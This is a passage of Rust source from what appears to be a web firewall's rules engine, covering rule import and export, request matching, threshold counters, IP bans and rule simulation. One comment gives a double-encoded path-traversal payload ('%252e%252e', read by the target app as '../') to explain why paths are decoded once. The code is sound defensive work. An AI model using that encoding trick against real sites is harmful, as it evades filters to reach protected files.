            .position(|compiled| compiled.rule.id == id)
            .ok_or_else(|| "rule not found".to_string())?;
        let mut rule = inner.rules[index].rule.clone();
        if let Some(name) = patch.name {
            rule.name = name;
        }
        if let Some(description) = patch.description {
            rule.description = description;
        }
        if let Some(enabled) = patch.enabled {
            rule.enabled = enabled;
        }
        if let Some(dry_run) = patch.dry_run {
            rule.dry_run = dry_run;
        }
        if let Some(host_id) = patch.host_id {
            rule.host_id = host_id;
        }
        if let Some(when) = patch.when {
            rule.when = when;
        }
        if let Some(threshold) = patch.threshold {
            rule.threshold = threshold;
        }
        if let Some(window_s) = patch.window_s {
            rule.window_s = window_s;
        }
        if let Some(action) = patch.action {
            rule.action = action;
        }
        validate(&rule)?;
        inner.rules[index] = Compiled::try_new(rule.clone())?;
        // When a rule changes, its old counters only confuse.
        inner.counters.retain(|(rule_id, _), _| rule_id != id);
        inner.dom_cache.clear();
        self.persist_rules_locked(&inner);
        Ok(rule)
    }

    /// Deletes a user rule. Builtin ones are disabled, not deleted.
    pub fn delete(&self, id: &str) -> Result<bool, String> {
        let mut inner = self.inner.lock().unwrap();
        let Some(index) = inner
            .rules
            .iter()
            .position(|compiled| compiled.rule.id == id)
        else {
            return Ok(false);
        };
        if inner.rules[index].rule.builtin {
            return Err("builtin rules are disabled, not deleted".to_string());
        }
        inner.rules.remove(index);
        inner.counters.retain(|(rule_id, _), _| rule_id != id);
        for list in inner.bindings.values_mut() {
            list.retain(|binding| binding.rule_id != id);
        }
        inner.dom_cache.clear();
        self.persist_rules_locked(&inner);
        Ok(true)
    }

    /// The library as a file another installation can read. By default only the rules somebody
    /// made here travel: the builtins ship with the product and importing them elsewhere only
    /// produces a wall of skipped names. `include_builtins` is for reading the whole set.
    pub fn export_pack(&self, include_builtins: bool) -> Value {
        let inner = self.inner.lock().unwrap();
        let rules: Vec<Rule> = inner
            .rules
            .iter()
            .filter(|compiled| compiled.rule.is_global())
            .filter(|compiled| include_builtins || !compiled.rule.builtin)
            .map(|compiled| compiled.rule.clone())
            .collect();
        json!({
            "format": PACK_FORMAT,
            "version": PACK_VERSION,
            "product": format!("Guaita {}", env!("CARGO_PKG_VERSION")),
            "exported_at_ms": now_ms(),
            "rules": rules,
        })
    }

    /// Imports a pack (`{"rules": […]}`, a Guaita export or a bare array). Every rule arrives as
    /// a library rule of this installation: the id is regenerated, the host and the builtin flag
    /// are dropped, and nothing is bound to a host — enabling it there stays a decision.
    ///
    /// A rule whose name already exists is skipped, or updated in place with `replace` (its
    /// `enabled`, its `dry_run` and the host bindings stay as they are, so a reimport of a fixed
    /// pack does not switch anything back on). Builtins are never touched.
    pub fn import_pack(&self, value: &Value, replace: bool) -> Result<ImportReport, String> {
        let items: Vec<Value> = match value {
            Value::Array(items) => items.clone(),
            Value::Object(map) => {
                if let Some(format) = map.get("format").and_then(|format| format.as_str())
                    && format != PACK_FORMAT
                {
                    return Err(format!("that is not a Guaita rule pack (format: {format})"));
                }
                if let Some(version) = map.get("version").and_then(|version| version.as_u64())
                    && version > PACK_VERSION as u64
                {
                    return Err(format!(
                        "the pack was written by a newer Guaita (version {version})"
                    ));
                }
                match map.get("rules") {
                    Some(Value::Array(items)) => items.clone(),
                    _ => return Err("the file has no `rules` list".to_string()),
                }
            }
            _ => return Err("the file is not a rule pack".to_string()),
        };
        // An empty list is a legitimate pack (an installation with no rules of its own): it
        // imports nothing and says so, instead of failing like a broken file.
        let mut report = ImportReport::default();
        let mut inner = self.inner.lock().unwrap();
        for item in items {
            let mut incoming: Rule = match serde_json::from_value(item) {
                Ok(rule) => rule,
                Err(err) => {
                    report.skipped.push(ImportSkip {
                        name: String::new(),
                        reason: format!("invalid rule: {err}"),
                    });
                    continue;
                }
            };
            // What arrives is a definition, not a position: ids and hosts are local to the file
            // they came from, and a builtin is product text that already exists here.
            incoming.id.clear();
            incoming.builtin = false;
            incoming.builtin_rev = 0;
            incoming.host_id.clear();
            incoming.created_at_ms = 0;
            let name = incoming.name.trim().to_string();
            if name.is_empty() {
                report.skipped.push(ImportSkip {
                    name: String::new(),
                    reason: "the rule has no name".to_string(),
                });
                continue;
            }
            let existing = inner
                .rules
                .iter()
                .position(|compiled| compiled.rule.name.eq_ignore_ascii_case(&name));
            if let Some(index) = existing {
                if inner.rules[index].rule.builtin {
                    report.skipped.push(ImportSkip {
                        name,
                        reason: "a builtin rule carries that name".to_string(),
                    });
                    continue;
                }
                if !replace {
                    report.skipped.push(ImportSkip {
                        name,
                        reason: "a rule with that name already exists".to_string(),
                    });
                    continue;
                }
                let id = inner.rules[index].rule.id.clone();
                let mut updated = inner.rules[index].rule.clone();
                updated.description = incoming.description;
                updated.when = incoming.when;
                updated.threshold = incoming.threshold;
                updated.window_s = incoming.window_s;
                updated.action = incoming.action;
                if let Err(err) = validate(&updated) {
                    report.skipped.push(ImportSkip { name, reason: err });
                    continue;
                }
                let compiled = Compiled::try_new(updated.clone())?;
                inner.rules[index] = compiled;
                inner.counters.retain(|(rule_id, _), _| rule_id != &id);
                report.updated.push(updated);
                continue;
            }
            if inner.rules.len() >= MAX_RULES {
                report.skipped.push(ImportSkip {
                    name,
                    reason: format!("maximum of {MAX_RULES} rules"),
                });
                continue;
            }
            if let Err(err) = validate(&incoming) {
                report.skipped.push(ImportSkip { name, reason: err });
                continue;
            }
            incoming.id = unique_id(&inner, "", &name)?;
            incoming.created_at_ms = now_ms();
            inner.rules.push(Compiled::try_new(incoming.clone())?);
            report.imported.push(incoming);
        }
        if !report.imported.is_empty() || !report.updated.is_empty() {
            inner.dom_cache.clear();
            self.persist_rules_locked(&inner);
        }
        Ok(report)
    }

    /// Active ban for an IP, if there is one. An IPv6 address matches its /64 ban and a CIDR ban
    /// (a community prefix) matches any address inside it.
    pub fn is_banned(&self, ip: &str) -> Option<Ban> {
        if ip.trim().is_empty() {
            return None;
        }
        let mut inner = self.inner.lock().unwrap();
        let found = ban_for(&inner, ip).cloned();
        match found {
            Some(ban) if ban.until_ms > now_ms() => Some(ban),
            Some(ban) => {
                inner.bans.remove(&ban.ip);
                rebuild_ban_index(&mut inner);
                None
            }
            None => None,
        }
    }

    /// Evaluates the request rules. Records the hit and, when due, returns the action.
    pub fn check_request(&self, req: &RequestInfo<'_>) -> Decision {
        if is_allowlisted(req.client_ip) {
            return Decision::Pass;
        }
        // The rules read the path and the query decoded once (see `decoded_uri`), so what they are
        // matched against is a copy that borrows the decoded pair.
        let (path, query) = decoded_uri(req);
        let seen = RequestInfo {
            path: &path,
            query: &query,
            ..*req
        };
        let req = &seen;
        let mut inner = self.inner.lock().unwrap();
        let now = Instant::now();
        let mut decision = Decision::Pass;
        let key = counter_key(req);
        let indexes: Vec<usize> = inner
            .rules
            .iter()
            .enumerate()
            .filter(|(_, compiled)| {
                let rule = &compiled.rule;
                applies(&inner.bindings, rule, req.host_id)
                    && !rule.is_response_rule()
                    && !rule.is_dom()
            })
            .map(|(index, _)| index)
            .collect();

        for index in indexes {
            if !matches_request(&inner.rules[index], req, false) {
                continue;
            }
            let binding =
                binding_for(&inner.bindings, &inner.rules[index].rule.id, req.host_id).cloned();
            let rule = effective(&inner.rules[index].rule, binding.as_ref());
            if !crosses_threshold(&mut inner, &rule, &key, now) {
                continue;
            }
            record_hit(&mut inner, &rule, req, None, rule.dry_run);
            if rule.dry_run {
                continue;
            }
            match rule.action.kind {
                ActionKind::Block => {
                    decision = Decision::Respond {
                        status: 403,
                        body: String::new(),
                        rule_id: rule.id.clone(),
                        rule_name: rule.name.clone(),
                    };
                }
                ActionKind::Status => {
                    decision = Decision::Respond {
                        status: normalize_status(rule.action.status, 403),
                        body: rule.action.body.clone(),
                        rule_id: rule.id.clone(),
                        rule_name: rule.name.clone(),
                    };
                }
                ActionKind::Redirect => {
                    decision = Decision::Redirect {
                        status: normalize_status(rule.action.status, 302),
                        to: rule.action.to.clone(),
                        rule_id: rule.id.clone(),
                        rule_name: rule.name.clone(),
                    };
                }
                ActionKind::Ban => {
                    if place_ban(self, &mut inner, &rule, req).is_some() {
                        decision = Decision::Respond {
                            status: 403,
                            body: String::new(),
                            rule_id: rule.id.clone(),
                            rule_name: rule.name.clone(),
                        };
                    }
                }
                ActionKind::Log => {}
                // DOM rules do not respond here: they apply to the response body.
                ActionKind::Dom => {}
            }
            // A core response cuts the chain: the next rule has nothing to do with it.
            if !matches!(decision, Decision::Pass) {
                break;
            }
        }
        decision
    }

    /// Evaluates the response rules (behaviour counters) and returns the new ban, if any.
    ///
    /// This is the fallback used while the traffic log is off: with the log on,
    /// [`Self::observe_log`] is the one that counts and this path would double every hit.
    pub fn observe_response(&self, req: &RequestInfo<'_>, status: u16) -> Option<Ban> {
        self.count(req, status, false, false)
    }

    /// Feeds a request nginx already wrote to its traffic log.
    ///
    /// The log is the source for the status rules on **every** host, inspected or not: it is the
    /// only place where nginx's own `401` (the basic auth of the Access lists) and the traffic of
    /// hosts without inspection appear. The attribute rules whose action can wait for the
    /// response (ban, log) are evaluated here too, but only for hosts the core does not inspect:
    /// on an inspected host the request already went through [`Self::check_request`] and would
    /// count twice.
    pub fn observe_log(
        &self,
        req: &RequestInfo<'_>,
        status: u16,
        inspected: bool,
        access_auth: bool,
    ) -> Option<Ban> {
        self.count(req, status, !inspected, access_auth)
    }

    /// `attribute`: also the request rules whose action is decided after the response.
    /// `access_auth`: nginx answered 401 itself because the Access list's password was wrong.
    fn count(
        &self,
        req: &RequestInfo<'_>,
        status: u16,
        attribute: bool,
        access_auth: bool,
    ) -> Option<Ban> {
        if is_allowlisted(req.client_ip) {
            return None;
        }
        // Same decoded view as `check_request`: an attribute rule evaluated from the traffic log
        // has to see what the request phase would have seen.
        let (path, query) = decoded_uri(req);
        let seen = RequestInfo {
            path: &path,
            query: &query,
            ..*req
        };
        let req = &seen;
        let mut inner = self.inner.lock().unwrap();
        let now = Instant::now();
        let mut placed: Option<Ban> = None;
        let key = counter_key(req);
        let indexes: Vec<usize> = inner
            .rules
            .iter()
            .enumerate()
            .filter(|(_, compiled)| {
                let rule = &compiled.rule;
                if rule.is_dom() || !applies(&inner.bindings, rule, req.host_id) {
                    return false;
                }
                if rule.is_response_rule() {
                    return rule.when.status.contains(&status);
                }
                attribute && !rule.action.needs_inspection()
            })
            .map(|(index, _)| index)
            .collect();

        for index in indexes {
            if !matches_request(&inner.rules[index], req, access_auth) {
                continue;
            }
            let binding =
                binding_for(&inner.bindings, &inner.rules[index].rule.id, req.host_id).cloned();
            let rule = effective(&inner.rules[index].rule, binding.as_ref());
            if !crosses_threshold(&mut inner, &rule, &key, now) {
                continue;
            }
            record_hit(&mut inner, &rule, req, Some(status), rule.dry_run);
            if rule.dry_run {
                continue;
            }
            if rule.action.kind == ActionKind::Ban {
                placed = place_ban(self, &mut inner, &rule, req);
            }
        }
        placed
    }

    pub fn bans(&self) -> Vec<Ban> {
        let mut inner = self.inner.lock().unwrap();
        let now = now_ms();
        inner.bans.retain(|_, ban| ban.until_ms > now);
        rebuild_ban_index(&mut inner);
        let mut list: Vec<Ban> = inner.bans.values().cloned().collect();
        list.sort_by_key(|ban| std::cmp::Reverse(ban.created_at_ms));
        list
    }

    /// The addresses a rule asked to challenge, and the reason.
    pub fn challenges(&self) -> Vec<crate::challenge::Entry> {
        self.inner.lock().unwrap().challenges.active()
    }

    /// The addresses to write into nginx's challenge map.
    pub fn challenged_ips(&self) -> Vec<String> {
        self.inner.lock().unwrap().challenges.ips()
    }

    /// The visitor ids to write into nginx's visitor challenge map.
    pub fn challenged_vids(&self) -> Vec<String> {
        self.inner.lock().unwrap().challenges.visitors()
    }

    pub fn is_challenged(&self, ip: &str) -> Option<crate::challenge::Entry> {
        self.inner.lock().unwrap().challenges.is_challenged(ip)
    }

    /// The challenge in force for a visitor id, if any.
    pub fn visitor_challenged(&self, visitor: &str) -> Option<crate::challenge::Entry> {
        self.inner
            .lock()
            .unwrap()
            .challenges
            .visitor_challenged(visitor)
    }

    /// The challenge a request has to answer: the visitor's or the address's.
    pub fn challenge_for(&self, ip: &str, visitor: &str) -> Option<crate::challenge::Entry> {
        self.inner.lock().unwrap().challenges.entry_for(ip, visitor)
    }

    pub fn lift_challenge(&self, id: &str) -> bool {
        self.inner.lock().unwrap().challenges.lift(id)
    }

    /// Lifts a ban. Returns `false` if it did not exist.
    /// A ban that came from a community list: not manual (a manual ban wins and is not replaced),
    /// tagged with its source so it can be lifted as a group.
    pub fn ban_community(
        &self,
        ip: &str,
        ttl_s: u64,
        source_id: &str,
        source_name: &str,
        reason: &str,
    ) -> Result<Ban, String> {
        let ip = normalize_community_target(ip)?;
        let mut inner = self.inner.lock().unwrap();
        // A manual ban is the operator's decision: never overwrite it with an imported one.
        if let Some(existing) = ban_for(&inner, &ip).cloned()
            && (existing.manual || !existing.rule_id.starts_with("community:"))
        {
            return Err("already banned".to_string());
        }
        let strikes = inner.strikes.entry(ip.clone()).or_default();
        strikes.count = strikes.count.saturating_add(1);
        let ban = Ban {
            ip: ip.clone(),
            host_id: String::new(),
            rule_id: format!("community:{source_id}"),
            rule_name: source_name.to_string(),
            reason: reason.trim().to_string(),
            manual: false,
            created_at_ms: now_ms(),
            until_ms: now_ms() + ttl_s.clamp(60, 31_536_000) * 1000,
            strikes: strikes.count,
            evidence: Vec::new(),
        };
        index_ban_key(&mut inner, &ip);
        inner.bans.insert(ip, ban.clone());
        self.persist_bans_locked(&inner);
        Ok(ban)
    }

    /// The same as `ban_community` for a whole list, with one write instead of one per address:
    /// a feed can bring thousands and each save rewrites the file.
    pub fn ban_community_batch(
        &self,
        ips: &[String],
        ttl_s: u64,
        source_id: &str,
        source_name: &str,
        reason: &str,
    ) -> (usize, usize) {
        let mut applied = 0;
        let mut skipped = 0;
        let mut inner = self.inner.lock().unwrap();
        let now = now_ms();
        let until = now + ttl_s.clamp(60, 31_536_000) * 1000;
        for ip in ips {
            let Ok(ip) = normalize_community_target(ip) else {
                skipped += 1;
                continue;
            };
            if let Some(existing) = ban_for(&inner, &ip).cloned()
                && (existing.manual || !existing.rule_id.starts_with("community:"))
            {
                skipped += 1;
                continue;
            }
            let strikes = {
                let entry = inner.strikes.entry(ip.clone()).or_default();
                entry.count = entry.count.saturating_add(1);
                entry.count
            };
            index_ban_key(&mut inner, &ip);
            inner.bans.insert(
                ip.clone(),
                Ban {
                    ip: ip.clone(),
                    host_id: String::new(),
                    rule_id: format!("community:{source_id}"),
                    rule_name: source_name.to_string(),
                    reason: reason.trim().to_string(),
                    manual: false,
                    created_at_ms: now,
                    until_ms: until,
                    strikes,
                    evidence: Vec::new(),
                },
            );
            applied += 1;
        }
        if applied > 0 {
            self.persist_bans_locked(&inner);
        }
        (applied, skipped)
    }

    /// Lifts every ban that a community list brought in, and nothing else.
    pub fn unban_community(&self) -> usize {
        let mut inner = self.inner.lock().unwrap();
        let before = inner.bans.len();
        inner
            .bans
            .retain(|_, ban| !ban.rule_id.starts_with("community:"));
        rebuild_ban_index(&mut inner);
        let removed = before - inner.bans.len();
        if removed > 0 {
            self.persist_bans_locked(&inner);
        }
        removed
    }

    pub fn unban(&self, ip: &str) -> bool {
        let mut inner = self.inner.lock().unwrap();
        let key = inner.bans.get(ip).map(|_| ip.to_string()).or_else(|| {
            let normalized = ban_key_for(ip);
            inner.bans.contains_key(&normalized).then_some(normalized)
        });
        let removed = key
            .as_deref()
            .and_then(|key| inner.bans.remove(key))
            .is_some();
        if removed {
            rebuild_ban_index(&mut inner);
            self.persist_bans_locked(&inner);
        }
        removed
    }

    /// A ban placed by a policy outside the rules engine (for example a blocked ASN seen on a
    /// host without inspection). It is not manual: a manual ban cancels it and a community list
    /// never replaces it.
    pub fn ban_system(
        &self,
        ip: &str,
        ttl_s: u64,
        rule_id: &str,
        rule_name: &str,
        reason: &str,
    ) -> Result<Ban, String> {
        let ip = canonical_ban_target(ip)?;
        let mut inner = self.inner.lock().unwrap();
        let now = now_ms();
        if ban_for(&inner, &ip).is_some_and(|existing| existing.until_ms > now) {
            return Err("already banned".to_string());
        }
        let strikes = inner.strikes.entry(ip.clone()).or_default();
        strikes.count = strikes.count.saturating_add(1);
        let ban = Ban {
            ip: ip.clone(),
            host_id: String::new(),
            rule_id: rule_id.to_string(),
            rule_name: rule_name.to_string(),
            reason: reason.trim().to_string(),
            manual: false,
            created_at_ms: now,
            until_ms: now + ttl_s.clamp(60, 31_536_000) * 1000,
            strikes: strikes.count,
            evidence: Vec::new(),
        };
        index_ban_key(&mut inner, &ip);
        inner.bans.insert(ip, ban.clone());
        self.persist_bans_locked(&inner);
        self.remember_ban(&mut inner, &ban);
        Ok(ban)
    }

    /// Manual ban: cancels the automatic one for that IP until it expires.
    pub fn ban_manual(&self, ip: &str, ttl_s: u64, reason: &str) -> Result<Ban, String> {
        let ip = canonical_ban_target(ip)?;
        let mut inner = self.inner.lock().unwrap();
        let strikes = inner.strikes.entry(ip.clone()).or_default();
        strikes.count = strikes.count.saturating_add(1);
        let ban = Ban {
            ip: ip.clone(),
            host_id: String::new(),
            rule_id: String::new(),
            rule_name: "manual".to_string(),
            reason: reason.trim().to_string(),
            manual: true,
            created_at_ms: now_ms(),
            until_ms: now_ms() + ttl_s.clamp(60, 31_536_000) * 1000,
            strikes: strikes.count,
            evidence: Vec::new(),
        };
        index_ban_key(&mut inner, &ip);
        inner.bans.insert(ip, ban.clone());
        self.persist_bans_locked(&inner);
        self.remember_ban(&mut inner, &ban);
        Ok(ban)
    }

    /// Full summary for the panel: rules, activity, bans and totals.
    pub fn overview(&self) -> Value {
        let mut inner = self.inner.lock().unwrap();
        let now = now_ms();
        inner
            .recent
            .retain(|hit| now.saturating_sub(hit.ts_ms) < 86_400_000);
        inner.bans.retain(|_, ban| ban.until_ms > now);
        rebuild_ban_index(&mut inner);

        let rules: Vec<Rule> = inner
            .rules
            .iter()
            .map(|compiled| compiled.rule.clone())
            .collect();
        let enabled = rules.iter().filter(|rule| rule.enabled).count();
        let mut bans: Vec<Ban> = inner.bans.values().cloned().collect();
        bans.sort_by_key(|ban| std::cmp::Reverse(ban.created_at_ms));
        let recent: Vec<Hit> = inner.recent.iter().rev().cloned().collect();
        let hits_24h = recent.len();
        let blocked = recent
            .iter()
            .filter(|hit| !hit.simulated && hit.status == Some(403))
            .count();

        json!({
            "rules": rules,
            "count": rules.len(),
            "enabled": enabled,
            "activity": inner.activity,
            "recent": recent,
            "bans": bans,
            "stats": {
                "rules": rules.len(),
                "enabled": enabled,
                "bans": bans.len(),
                "hits_24h": hits_24h,
                "blocked_24h": blocked,
            },
        })
    }

    /// Tests a rule against requests already seen, without touching counters or bans.
    pub fn simulate(&self, id: &str, samples: &[RequestSample]) -> Result<Value, String> {
        let (compiled, bindings) = {
            let inner = self.inner.lock().unwrap();
            let found = inner
                .rules
                .iter()
                .find(|compiled| compiled.rule.id == id)
                .ok_or_else(|| "rule not found".to_string())?;
            (
                Compiled::try_new(found.rule.clone())?,
                inner.bindings.clone(),
            )
        };
        let rule = &compiled.rule;
        let window_ms = rule.window_s * 1000;

        // One bucket per visitor when the line carries one, the address otherwise. The address a
        // visitor used is kept for the listing, never as the key.
        let mut per_key: HashMap<String, (Vec<u64>, String, bool)> = HashMap::new();
        let mut matches = 0usize;
        for sample in samples {
            if !applies(&bindings, rule, &sample.host_id) {
                continue;
            }
            // The flows carry the query inside `path`; the log has it apart. Either way both
            // conditions see the right piece.
            let (path, query) = if sample.query.is_empty() {
                sample
                    .path
                    .split_once('?')
                    .unwrap_or((sample.path.as_str(), ""))
            } else {
                (sample.path.as_str(), sample.query.as_str())
            };
            let req = RequestInfo {
                host_id: &sample.host_id,
                method: &sample.method,
                path,
                query,
                client_ip: &sample.client_ip,
                user_agent: &sample.agent,
                profile: &sample.profile,
                asn: None,
                asn_class: "",
            };
            if !matches_request(&compiled, &req, false) {
                continue;
            }
            // Non-empty status = filter (response rules and DOM rules with a status).
            if !rule.when.status.is_empty() {
                let counts = sample
                    .status
                    .map(|status| rule.when.status.contains(&status))
                    .unwrap_or(false);
                if !counts {
                    continue;
                }
            }
            matches += 1;
            // The allowlist (loopback and private ranges) always wins: the line matches, but the
            // IP behind it can never be banned, so it is not offered as an offender.
            if is_allowlisted(&sample.client_ip) {
                continue;
            }
            let key = counter_key(&req);
            let named = !sample.profile.trim().is_empty();
            let entry = per_key
                .entry(key)
                .or_insert_with(|| (Vec::new(), sample.client_ip.clone(), named));
            entry.0.push(sample.at_ms);
        }

        let mut offenders: Vec<Value> = Vec::new();
        for (key, (mut times, ip, named)) in per_key {
            times.sort_unstable();
            let would =
                rule.threshold == 0 || max_in_window(&times, window_ms) >= rule.threshold as usize;
            if !would {
                continue;
            }
            let visitor = if named { key } else { String::new() };
            offenders.push(json!({
                "ip": ip,
                "visitor": visitor,
                "hits": times.len(),
                "first_ms": times.first().copied().unwrap_or_default(),
                "last_ms": times.last().copied().unwrap_or_default(),
            }));
        }
        offenders.sort_by(|a, b| {
            b["hits"]
                .as_u64()
                .unwrap_or_default()
                .cmp(&a["hits"].as_u64().unwrap_or_default())
        });
        Ok(json!({
            "rule_id": rule.id,
            "flows": samples.len(),
            "matches": matches,
            "threshold": rule.threshold,
            "window_s": rule.window_s,
            "offenders": offenders,
        }))
    }

    fn persist_rules(&self) {
        let inner = self.inner.lock().unwrap();
        self.persist_rules_locked(&inner);
    }

    fn persist_rules_locked(&self, inner: &Inner) {
        let rules: Vec<&Rule> = inner.rules.iter().map(|compiled| &compiled.rule).collect();
        if let Ok(raw) = serde_json::to_vec_pretty(&json!({
            "rules": rules,
            "bindings": inner.bindings,
        })) {
            let _ = write_atomic(&self.rules_path, &raw);
        }
    }

    fn persist_bans_locked(&self, inner: &Inner) {
        let file = BanFile {
            bans: inner.bans.values().cloned().collect(),
            strikes: inner.strikes.clone(),
        };
        if let Ok(raw) = serde_json::to_vec_pretty(&file) {
            let _ = write_atomic(&self.bans_path, &raw);
        }
    }

    /// Notes a ban in the history that outlives it. Bounded by count and age, and written
    /// unless the operator turned the on-disk history off.
    fn remember_ban(&self, inner: &mut Inner, ban: &Ban) {
        inner.history.push_back(BanRecord {
            ip: ban.ip.clone(),
            host_id: ban.host_id.clone(),
            rule_id: ban.rule_id.clone(),
            rule_name: ban.rule_name.clone(),
            reason: ban.reason.clone(),
            manual: ban.manual,
            created_at_ms: ban.created_at_ms,
            until_ms: ban.until_ms,
            strikes: ban.strikes,
        });
        while inner.history.len() > BAN_HISTORY {
            inner.history.pop_front();
        }
        self.persist_history_locked(inner);
    }

    fn persist_history_locked(&self, inner: &Inner) {
        if !self.persist_history.load(Ordering::Relaxed) {
            return;
        }
        let file = BanHistoryFile {
            version: BAN_HISTORY_VERSION,
            entries: inner.history.iter().cloned().collect(),
        };
        if let Ok(raw) = serde_json::to_vec_pretty(&file) {
            let _ = write_atomic(&self.history_path, &raw);
        }
    }

    /// Bans that already happened, newest first, expired or not: what the panel shows as the
    /// history of the firewall instead of only what is blocked right now.
    pub fn ban_history(&self) -> Vec<BanRecord> {
        let inner = self.inner.lock().unwrap();
        inner.history.iter().rev().cloned().collect()
    }

    /// On-disk history on or off. Off deletes the file: the switch exists to save disk space,
    /// so leaving what was already written behind would defeat it.
    pub fn set_history(&self, on: bool) {
        self.persist_history.store(on, Ordering::Relaxed);
        if !on {
            let _ = std::fs::remove_file(&self.history_path);
            let _ = std::fs::remove_file(self.history_path.with_extension("json.tmp"));
        }
    }

    pub fn history_on_disk(&self) -> bool {
        self.persist_history.load(Ordering::Relaxed)
    }

    pub fn history_bytes(&self) -> u64 {
        std::fs::metadata(&self.history_path)
            .map(|meta| meta.len())
            .unwrap_or(0)
    }
}

impl Compiled {
    fn try_new(rule: Rule) -> Result<Compiled, String> {
        let compile = |pattern: &str, field: &str| -> Result<Option<Regex>, String> {
            let pattern = pattern.trim();
            if pattern.is_empty() {
                return Ok(None);
            }
            Regex::new(pattern)
                .map(Some)
                .map_err(|err| format!("{field}: {err}"))
        };
        Ok(Compiled {
            path: compile(&rule.when.path, "path")?,
            query: compile(&rule.when.query, "query")?,
            agent: compile(&rule.when.agent, "user-agent")?,
            rule,
        })
    }
}

// ---------------------------------------------------------------------------------------------
// Evaluation
// ---------------------------------------------------------------------------------------------

fn matches_request(compiled: &Compiled, req: &RequestInfo<'_>, access_auth: bool) -> bool {
    let conditions = &compiled.rule.when;
    if !conditions.method.trim().is_empty() && !method_matches(&conditions.method, req.method) {
        return false;
    }
    if !conditions.asn.trim().is_empty() && !asn_matches(&conditions.asn, req.asn) {
        return false;
    }
    if !conditions.asn_class.trim().is_empty()
        && !conditions
            .asn_class
            .trim()
            .eq_ignore_ascii_case(req.asn_class)
    {
        return false;
    }
    let failed_access = conditions.access_auth && access_auth;
    let has_route = compiled.path.is_some() || compiled.query.is_some() || compiled.agent.is_some();
    // `access_auth` alone (no path, query or agent) matches only the Access list's failed
    // password; with a route it adds those failures to what the route already matches.
    if conditions.access_auth && !has_route {
        return failed_access;
    }
    if !failed_access {
        if let Some(path) = &compiled.path
            && !path.is_match(req.path)
        {
            return false;
        }
        if let Some(query) = &compiled.query
            && !query.is_match(req.query)
        {
            return false;
        }
        if let Some(agent) = &compiled.agent
            && !agent.is_match(req.user_agent)
        {
            return false;
        }
    }
    true
}

/// `POST`, or a list of them (`TRACE|TRACK|DEBUG|CONNECT`).
///
/// Methods are fixed tokens, so a list is compared token by token and never as a regex: a pattern
/// there is one typo away from matching more than intended, and this field is not where anybody
/// expects one.
/// AS numbers in a condition: `AS15169`, `15169`, several separated by `|`, `,` or spaces.
fn parse_asn_list(condition: &str) -> Option<Vec<u32>> {
    let mut out = Vec::new();
    for token in condition.split(['|', ',', ' ', ';']) {
        let token = token.trim();
        if token.is_empty() {
            continue;
        }
        let digits = token
            .strip_prefix("AS")
            .or_else(|| token.strip_prefix("as"))
            .unwrap_or(token);
        let number: u32 = digits.parse().ok()?;
        if number == 0 {
            return None;
        }
        if !out.contains(&number) {
            out.push(number);
        }
    }
    Some(out).filter(|list| !list.is_empty())
}

fn asn_matches(condition: &str, asn: Option<u32>) -> bool {
    let Some(asn) = asn else { return false };
    parse_asn_list(condition).is_some_and(|list| list.contains(&asn))
}

fn method_matches(condition: &str, method: &str) -> bool {
    condition
        .split('|')
        .any(|token| token.trim().eq_ignore_ascii_case(method))
}

/// The path and the query as the rules read them: percent-decoded **once**.
///
/// nginx hands the core the request line exactly as the client wrote it, so a payload encoded
/// twice arrives as `%252e%252e` — which contains no `%2e%2e` — while the app it aims at decodes it
/// twice and reads `../`. Decoding one level here, once per request and not once per rule, leaves
/// a single-encoded payload as it was and gives the double-encoded one the shape the patterns
/// already know. `+` is not touched: in a path it is a literal character, and turning it into a
/// space in a query would rewrite values the app may compare byte for byte.
fn decoded_uri<'a>(req: &RequestInfo<'a>) -> (Cow<'a, str>, Cow<'a, str>) {
    (decode_once(req.path), decode_once(req.query))
}

/// Percent-decodes one level. A result that is not valid UTF-8 is left as it came: a text pattern
/// has nothing to say about it, and the raw value is closer to what the client sent than a lossy
/// copy that would also stop matching its own raw form.
fn decode_once(value: &str) -> Cow<'_, str> {
    if !value.contains('%') {
        return Cow::Borrowed(value);
    }
    let bytes = value.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        let decoded = match (bytes[index], bytes.get(index + 1), bytes.get(index + 2)) {
            (b'%', Some(high), Some(low)) => hex_value(*high)
                .zip(hex_value(*low))
                .map(|(high, low)| (high << 4) | low),
            _ => None,
        };
        match decoded {
            Some(byte) => {
                out.push(byte);
                index += 3;
            }
            None => {
                out.push(bytes[index]);
                index += 1;
            }
        }
    }
    match String::from_utf8(out) {
        Ok(text) => Cow::Owned(text),
        Err(_) => Cow::Borrowed(value),
    }
}

fn hex_value(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

/// What the sliding window counts: the visitor when the request presents a valid id, the address
/// otherwise, normalised so IPv6 counts by /64 like the nginx limit key. Counting the address
/// for a browser that has an id would make the whole NAT share the threshold, and the first
/// neighbour to trip it would answer for the others.
fn counter_key(req: &RequestInfo<'_>) -> String {
    if !req.profile.trim().is_empty() {
        req.profile.trim().to_string()
    } else {
        normalize_limit_key(req.client_ip)
    }
}

/// Adds a hit and says whether the rule reaches its threshold. Without one it always fires.
fn crosses_threshold(inner: &mut Inner, rule: &Rule, ip: &str, now: Instant) -> bool {
    if rule.threshold == 0 || rule.window_s == 0 {
        return true;
    }
    let key = (rule.id.clone(), ip.to_string());
    let window = Duration::from_secs(rule.window_s);
    let reached = {
        let entry = inner.counters.entry(key).or_default();
        while let Some(front) = entry.front() {
            if now.duration_since(*front) > window {
                entry.pop_front();
            } else {
                break;
            }
        }
        entry.push_back(now);
        // Only the last `threshold` hits are kept: memory does not grow with traffic and the
        // threshold still measures the same window.
        while entry.len() > rule.threshold as usize {
            entry.pop_front();
        }
        entry.len() >= rule.threshold as usize
    };
    if inner.counters.len() > MAX_TRACKED {
        inner.counters.retain(|_, hits| !hits.is_empty());
        if inner.counters.len() > MAX_TRACKED {
            inner.counters.clear();
        }
    }
    reached
}

fn record_hit(
    inner: &mut Inner,
    rule: &Rule,
    req: &RequestInfo<'_>,
    status: Option<u16>,
    simulated: bool,
) {
    let stat = inner.activity.entry(rule.id.clone()).or_default();
    stat.hits = stat.hits.saturating_add(1);
    stat.last_ms = now_ms();
    if inner.recent.len() >= MAX_HITS {
        inner.recent.pop_front();
    }
    // Stable code: the panel supplies the label in its own language.
    let action = match rule.action.kind {
        ActionKind::Block => "block",
        ActionKind::Status => "respond",
        ActionKind::Redirect => "redirect",
        ActionKind::Ban => "ban",
